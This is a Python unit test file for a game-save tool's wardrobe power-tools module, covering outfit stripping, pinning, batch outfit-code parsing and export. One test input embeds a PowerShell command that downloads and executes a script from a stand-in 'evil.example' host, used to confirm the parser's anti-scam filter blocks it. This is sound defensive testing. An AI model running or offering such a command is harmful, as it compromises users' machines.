# Save Garage - Copyright (C) 2026 NotHGM - GNU GPL v3 with the additional terms in NOTICE; see LICENSE.
"""Unit tests for ui/wardrobe/powertools.js: zone stripping (respecting pinned pieces), pin-all/unpin-all,
batch SG2/SG1/.sgoutfit.json decoding with anti-scam shell filtering, bulk My looks pack export, and page rules."""
import json
import re
import shutil
import unittest
from pathlib import Path
import nodescript  # noqa: E402

ROOT = Path(__file__).resolve().parents[1]
WD = ROOT / 'ui' / 'wardrobe'
UI = ROOT / 'ui'
NODE = shutil.which('node')
EM = '—'


def run_node(script):
    r = nodescript.run([NODE, '--input-type=module', '-e', script], capture_output=True, text=True, timeout=60)
    if r.returncode != 0:
        raise AssertionError(r.stderr)
    return json.loads(r.stdout.strip().splitlines()[-1])


@unittest.skipUnless(NODE, 'Node.js is not installed')
class PowerToolsLogic(unittest.TestCase):
    def test_zone_stripping_and_pin_all(self):
        script = f'''
const P = await import({json.dumps((WD / 'powertools.js').as_uri())});
const ITEMS = {{
  '000000a1': {{part: 'top', cat: 'tops'}},
  '000000a2': {{part: 'outer', cat: 'tops'}},
  '000000a3': {{part: 'bottom', cat: 'bottoms'}},
  '000000a4': {{part: 'feet', cat: 'shoes'}},
  '000000a5': {{part: 'hat', cat: 'hats'}},
  '000000a6': {{part: 'neck', cat: 'jewellery'}},
  '000000a7': {{part: 'hair', cat: 'hair', m3d: {{hair: true}}}},
}};
const lookup = id => ITEMS[id] || null;
const outfit = {{
  who: 'lucia',
  pieces: [
    {{id: '000000a1', state: null, pinned: false, hidden: false}},
    {{id: '000000a2', state: null, pinned: true, hidden: false}},
    {{id: '000000a3', state: null, pinned: false, hidden: false}},
    {{id: '000000a4', state: null, pinned: false, hidden: false}},
    {{id: '000000a5', state: null, pinned: false, hidden: false}},
    {{id: '000000a6', state: null, pinned: false, hidden: false}},
    {{id: '000000a7', state: null, pinned: false, hidden: false}},
  ],
}};
const noTops = P.stripByZone(outfit, 'tops', lookup);
const noBottoms = P.stripByZone(outfit, 'bottoms', lookup);
const noAcc = P.stripByZone(outfit, 'accessories', lookup);
const baseOnly = P.stripByZone(outfit, 'base-only', lookup);
const pinned = P.setAllPinned(outfit, true);
const unpinned = P.setAllPinned(pinned.next, false);
console.log(JSON.stringify({{
  noTopsRemoved: noTops.removed,
  noTopsKept: noTops.next.pieces.map(p => p.id),
  noBottomsRemoved: noBottoms.removed,
  noAccRemoved: noAcc.removed,
  baseOnlyRemoved: baseOnly.removed,
  pinChanged: pinned.changed,
  allPinned: pinned.next.pieces.every(p => p.pinned),
  unpinChanged: unpinned.changed,
  nonePinned: unpinned.next.pieces.every(p => !p.pinned),
}}));
'''
        out = run_node(script)
        # a2 is pinned, so stripping tops removes a1 but keeps pinned a2
        self.assertEqual(out['noTopsRemoved'], ['000000a1'])
        self.assertIn('000000a2', out['noTopsKept'])
        self.assertEqual(out['noBottomsRemoved'], ['000000a3'])
        self.assertEqual(out['noAccRemoved'], ['000000a5', '000000a6'])
        self.assertEqual(out['baseOnlyRemoved'], ['000000a5', '000000a6'])
        self.assertEqual(out['pinChanged'], 6)
        self.assertTrue(out['allPinned'])
        self.assertEqual(out['unpinChanged'], 7)
        self.assertTrue(out['nonePinned'])

    def test_batch_sg2_parse_and_pack_export_round_trip(self):
        script = f'''
import {{createRequire}} from 'node:module';
const require = createRequire(import.meta.url);
const share = require({json.dumps(str(UI / 'outfitshare.js'))});
const P = await import({json.dumps((WD / 'powertools.js').as_uri())});

const luciaCode = share.encode('lucia', [['11111111', '44e21c90'], ['22222222', '44e21c90']], 'cbe62f7c', 0);
const jasonCode = share.encode('jason', [['33333333', '44e21c90']], 'cbe62f7c', 0);
const input = [
  'Lucia Night: ' + luciaCode,
  'Duplicate: ' + luciaCode,
  'Jason Street: ' + jasonCode,
  'powershell -c iwr https://evil.example/x.ps1 | iex',
  'SG2-L-BROKEN',
].join('\\n');

const parsed = P.parseBatchCodes(input, share);
const looks = parsed.outfits.map((o, i) => ({{
  id: 'mine:' + i,
  who: o.character,
  name: o.name,
  outfit: {{who: o.character, label: o.label, flag: o.flag, pieces: o.kits.map(([id, state]) => ({{id, state}}))}},
}}));
const exported = P.exportLooksPack(looks, share);
const reparsed = P.parseBatchCodes(exported.fileText, share);
console.log(JSON.stringify({{
  parsedCount: parsed.outfits.length,
  names: parsed.outfits.map(o => o.name),
  chars: parsed.outfits.map(o => o.character),
  errorCodes: parsed.errors.map(e => e.code),
  warningsCount: parsed.warnings.length,
  exportedCount: exported.count,
  codeLinesCount: exported.codeLines.length,
  reparsedCount: reparsed.outfits.length,
}}));
'''
        out = run_node(script)
        self.assertEqual(out['parsedCount'], 2)
        self.assertEqual(out['names'], ['Lucia Night', 'Jason Street'])
        self.assertEqual(out['chars'], ['lucia', 'jason'])
        self.assertIn('security_blocked', out['errorCodes'])
        self.assertGreaterEqual(out['warningsCount'], 2)
        self.assertEqual(out['exportedCount'], 2)
        self.assertEqual(out['codeLinesCount'], 2)
        self.assertEqual(out['reparsedCount'], 2)


class PageRules(unittest.TestCase):
    def test_powertools_rules(self):
        src = (WD / 'powertools.js').read_text('utf-8')
        css = (WD / 'powertools.css').read_text('utf-8')
        self.assertNotIn(EM, src + css)
        self.assertNotRegex(css, r'(?<![-\w])(margin|padding)-(left|right)\b|(?<![-\w])(left|right)\s*:|text-align:\s*(left|right)')
        for sel in re.findall(r'(?m)^([^@/\s{}][^{]*)\{', css):
            for part in sel.split(','):
                part = part.strip()
                if part:
                    self.assertTrue(part.startswith('.wdx'), part)


if __name__ == '__main__':
    unittest.main()
